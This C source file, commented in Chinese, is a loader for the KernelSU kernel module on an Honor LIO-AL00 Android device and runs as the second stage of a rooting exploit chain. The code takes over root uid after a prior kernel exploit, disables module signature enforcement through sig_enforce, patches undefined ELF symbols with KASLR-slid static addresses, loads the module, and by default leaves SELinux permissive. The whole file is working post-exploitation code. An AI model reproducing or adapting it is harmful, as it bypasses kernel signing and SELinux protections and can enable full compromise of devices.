// load_ko_lio.c — LIO-AL00 版 kernelsu.ko 加载器
//
// 与 Honor 版 load_ko.c 的差异:
//   1) 不读 /proc/kallsyms（LIO 对 shell 封死）。所有 SHN_UNDEF 符号的运行时地址 =
//      静态地址(gen_symtab.py 生成) + KASLR slide（由 exploit 的 perf/bootid 泄漏给出）。
//   2) 把所有 UND 改写成 SHN_ABS + 绝对地址，模块加载器不再走 __ksymtab 查找。
//   3) 可选清空 __versions（也可先用 empty_versions.py 预处理）。
//   4) init_module(buf,len,params)，flags=0；IGNORE_* 在无 FORCE_LOAD 的内核上是陷阱。
//
// 用法:
//   ./load_ko_lio kernelsu.ko <slide_hex> [params] [flags]
//   slide 例: 0x105c080000
//
// v2 (2026-11-15 EXECROOT 链)：由 exploit 在 euid=0 后 execve 启动。
//   exec 时状态：ruid=原 shell、euid=0、cap_effective=full（bprm 合法填充）、
//   fsuid=0、全内核 SELinux permissive（exploit 早段翻转）、modules_disabled=0。
//   因此本程序全部走合法 syscall，不再依赖任何写原语：
//     1) setresuid/setresgid 完全合法化（CAP_SETUID/SETGID 已在手）；
//     2) sysfs 写 sig_enforce=0（第 5 轮 logcat 证明 DAC 放行、只差 AVC）；
//     3) init_module 后核对 /proc/modules；
//     4) 恢复 checkreqprot=0（翻转写的副作用 byte1=0x11）；
//     5) LOADER_REENFORCE=1 时再 echo 1 > /sys/fs/selinux/enforce。
//
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <unistd.h>
#include <elf.h>

#include "ksu_syms.h"

#ifndef SYS_init_module
#define SYS_init_module 105
#endif
#ifndef SYS_finit_module
#define SYS_finit_module 273
#endif

#define LOG(...) do { printf(__VA_ARGS__); fflush(stdout); fsync(STDOUT_FILENO); } while (0)

/* v3: 文件步进标记 —— adb 断连/设备重启后仍能取证 loader 死在哪一步。
 * 追加写 /data/local/tmp/loader_steps（每轮开头由 run 脚本清空）。 */
static void lmark(const char *s)
{
    int fd = open("/data/local/tmp/loader_steps", O_WRONLY | O_CREAT | O_APPEND,
                  0644);
    if (fd >= 0) {
        (void)!write(fd, s, strlen(s));
        fsync(fd);
        close(fd);
    }
}

static unsigned long lookup(const char *name)
{
    for (int i = 0; i < (int)KSU_SYMS_COUNT; i++) {
        if (!strcmp(ksu_syms[i].name, name))
            return ksu_syms[i].addr;
    }
    return 0;
}

static unsigned long g_slide;

/* v2: 写 1 字节到 sysfs/selinuxfs 节点；返回 1=写后读回匹配。 */
static int write_node(const char *path, const char *val)
{
    int fd = open(path, O_WRONLY | O_CLOEXEC);
    if (fd < 0) { LOG("[!] open-w %s: errno=%d\n", path, errno); return 0; }
    if (write(fd, val, strlen(val)) != (ssize_t)strlen(val)) {
        LOG("[!] write %s <- %s: errno=%d\n", path, val, errno);
        close(fd);
        return 0;
    }
    close(fd);
    char cur = '?';
    fd = open(path, O_RDONLY | O_CLOEXEC);
    if (fd >= 0) { (void)!read(fd, &cur, 1); close(fd); }
    LOG("[*] %s now=%c\n", path, cur);
    return cur == val[0];
}

/* v2: 从 /proc/modules 确认模块在列（shell 可读，无需任何特权）。 */
static int module_listed(const char *needle)
{
    int fd = open("/proc/modules", O_RDONLY | O_CLOEXEC);
    if (fd < 0) { LOG("[!] open /proc/modules: errno=%d\n", errno); return 0; }
    char buf[16384];
    ssize_t n = read(fd, buf, sizeof(buf) - 1);
    close(fd);
    if (n <= 0) return 0;
    buf[n] = 0;
    return strstr(buf, needle) != NULL;
}

int main(int argc, char **argv)
{
    setvbuf(stdout, NULL, _IONBF, 0);
    if (argc < 3) {
        LOG("usage: %s <module.ko> <slide_hex> [params] [flags]\n", argv[0]);
        return 2;
    }
    const char *path = argv[1];
    g_slide = strtoul(argv[2], NULL, 0);
    const char *params = argc > 3 ? argv[3] : "";
    int flags = argc > 4 ? atoi(argv[4]) : 0;
    lmark("L0-enter\n");

    /* v2 #1：exec 带来的半合法态（ruid=shell, euid=0, caps=full）→ 完全合法化。
     * 失败不致命（euid=0 + full caps 已够 init_module）。 */
    if (setresuid(0, 0, 0) == 0 && setresgid(0, 0, 0) == 0) {
        LOG("[+] legalized: uid=%d euid=%d gid=%d\n", getuid(), geteuid(), getgid());
        lmark("L1-legal\n");
    } else {
        LOG("[!] setresuid/gid errno=%d (继续，euid=%d caps=full 已够用)\n",
            errno, geteuid());
    }

    /* v2 #2：sig_enforce 清 0（sysfs 合法路径；permissive 下 AVC 全放行，
     * 第 5 轮 logcat 已证 DAC 层不挡）。 */
    if (getenv("LOADER_NO_SIGCLR") == NULL) {
        if (!write_node("/sys/module/module/parameters/sig_enforce", "0")) {
            LOG("[!] sig_enforce 未清 0；MODULE_SIG_FORCE 下将 EKEYREJECTED\n");
        }
    }

    int fd = open(path, O_RDONLY);
    if (fd < 0) { LOG("open %s: %m\n", path); return 2; }
    struct stat st;
    if (fstat(fd, &st)) { LOG("fstat: %m\n"); return 2; }
    size_t len = st.st_size;
    uint8_t *buf = malloc(len);
    if (!buf) { LOG("malloc %zu: %m\n", len); return 2; }
    ssize_t off = 0;
    while (off < (ssize_t)len) {
        ssize_t r = read(fd, buf + off, len - off);
        if (r <= 0) { LOG("read: %m\n"); return 2; }
        off += r;
    }
    close(fd);
    lmark("L3-koread\n");
    LOG("[*] %s: %zu bytes, slide=%#lx\n", path, len, g_slide);

    Elf64_Ehdr *eh = (Elf64_Ehdr *)buf;
    if (memcmp(eh->e_ident, ELFMAG, SELFMAG) || eh->e_machine != EM_AARCH64) {
        LOG("not an aarch64 ELF\n");
        return 2;
    }
    Elf64_Shdr *sh = (Elf64_Shdr *)(buf + eh->e_shoff);
    Elf64_Shdr *symtab = NULL;
    char *strtab = NULL;
    char *shstr = (char *)(buf + sh[eh->e_shstrndx].sh_offset);
    for (int i = 0; i < eh->e_shnum; i++) {
        if (sh[i].sh_type == SHT_SYMTAB) {
            symtab = &sh[i];
            strtab = (char *)(buf + sh[sh[i].sh_link].sh_offset);
        }
        const char *nm = shstr + sh[i].sh_name;
        if (!strcmp(nm, ".versions") || !strcmp(nm, "__versions")) {
            if (sh[i].sh_size) {
                LOG("[*] empty %s: 0x%lx bytes -> 0\n", nm, (unsigned long)sh[i].sh_size);
                sh[i].sh_size = 0;
                sh[i].sh_info = 0;
                sh[i].sh_entsize = 0;
            }
        }
    }
    if (!symtab) { LOG("no symtab\n"); return 2; }

    size_t nsyms = symtab->sh_size / sizeof(Elf64_Sym);
    Elf64_Sym *syms = (Elf64_Sym *)(buf + symtab->sh_offset);
    int nundef = 0, npatch = 0, nmiss = 0;
    for (size_t i = 0; i < nsyms; i++) {
        if (syms[i].st_shndx != SHN_UNDEF || !syms[i].st_name)
            continue;
        const char *nm = strtab + syms[i].st_name;
        if (!*nm)
            continue;
        nundef++;
        unsigned long a = lookup(nm);
        if (!a) {
            LOG("[!] UNRESOLVED: %s\n", nm);
            nmiss++;
            continue;
        }
        syms[i].st_shndx = SHN_ABS;
        syms[i].st_value = a + g_slide;
        syms[i].st_size = 0;
        npatch++;
    }
    LOG("[*] UND=%d patched=%d missing=%d (table=%d)\n",
        nundef, npatch, nmiss, (int)KSU_SYMS_COUNT);
    if (nmiss) {
        LOG("[-] aborting: unresolved symbols would fail init_module\n");
        lmark("L4-missing\n");
        return 3;
    }
    lmark("L4-patched\n");

    long rc;
    lmark("L5-preinit\n");
    if (flags == 0) {
        LOG("[*] init_module(buf,len,params) flags=0\n");
        rc = syscall(SYS_init_module, buf, len, params);
    } else {
        const char *tmp = "/data/local/tmp/.ksu_lio.ko";
        int w = open(tmp, O_WRONLY | O_CREAT | O_TRUNC, 0600);
        if (w < 0) { LOG("open %s: %m\n", tmp); return 2; }
        if (write(w, buf, len) != (ssize_t)len) { LOG("write: %m\n"); return 2; }
        fsync(w); close(w);
        int m = open(tmp, O_RDONLY | O_CLOEXEC);
        if (m < 0) { LOG("reopen: %m\n"); return 2; }
        LOG("[*] finit_module flags=%d\n", flags);
        rc = syscall(SYS_finit_module, m, params, flags);
    }
    if (rc == 0) {
        LOG("[+] module loaded OK\n");
        lmark("L6-loaded\n");
        /* v2 #3：/proc/modules 实证（init_module 返回 0 之外的独立证据）。 */
        if (module_listed("kernelsu")) {
            LOG("[+] /proc/modules 中已见 kernelsu ***\n");
        } else {
            LOG("[!] /proc/modules 未列 kernelsu（名字不同? 请人工核对）\n");
        }
        /* v2 #4：恢复翻转写的 checkreqprot 副作用（byte1=0x11 → 0）。
         * 必须在 re-enforce 之前做（Enforcing 后 shell 域写不了 selinuxfs）。 */
        write_node("/sys/fs/selinux/checkreqprot", "0");
        /* v2 #5：默认保持 permissive 供后续 magiskpolicy/ksud staging；
         * LOADER_REENFORCE=1 时立即恢复 Enforcing。 */
        if (getenv("LOADER_REENFORCE") != NULL) {
            if (write_node("/sys/fs/selinux/enforce", "1")) {
                LOG("[+] SELinux 已恢复 Enforcing\n");
            } else {
                LOG("[!] Enforcing 恢复失败，设备保持 permissive\n");
            }
        } else {
            LOG("[!] 注意：SELinux 保持 permissive（staging 用）；"
                "收尾请 echo 1 > /sys/fs/selinux/enforce 或 LOADER_REENFORCE=1\n");
        }
        return 0;
    }
    int e = errno;
    LOG("[-] load failed: errno=%d (%s)\n", e, strerror(e));
    {
        char mb[32];
        snprintf(mb, sizeof(mb), "L5-initfail-%d\n", e);
        lmark(mb);
    }
    if (e == EKEYREJECTED) LOG("    sig_enforce 仍为 1\n");
    if (e == ENOEXEC) LOG("    vermagic/modstruct 不匹配\n");
    if (e == ENOENT) LOG("    仍有未解析符号（看 dmesg）\n");
    if (e == EINVAL) LOG("    重定位/格式错误\n");
    if (e == EPERM) LOG("    modules 被禁/lockdown\n");
    if (e == EEXIST) LOG("    已加载\n");
    return 4;
}
